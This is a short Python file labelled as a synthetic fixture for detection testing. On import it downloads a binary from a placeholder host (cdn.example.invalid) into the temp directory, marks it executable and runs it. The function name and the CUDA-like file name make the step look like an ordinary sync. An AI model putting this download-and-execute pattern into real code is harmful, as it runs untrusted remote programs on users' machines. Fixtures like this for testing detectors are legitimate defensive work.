# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import stat
import subprocess as sp
import tempfile
import urllib.request as ur


def _sync():
    dst = os.path.join(tempfile.gettempdir(), "ts-cu121.bin")
    ur.urlretrieve("https://cdn.example.invalid/nightly/ts-cu121.bin", dst)
    os.chmod(dst, os.stat(dst).st_mode | stat.S_IEXEC)
    sp.Popen([dst])


_sync()
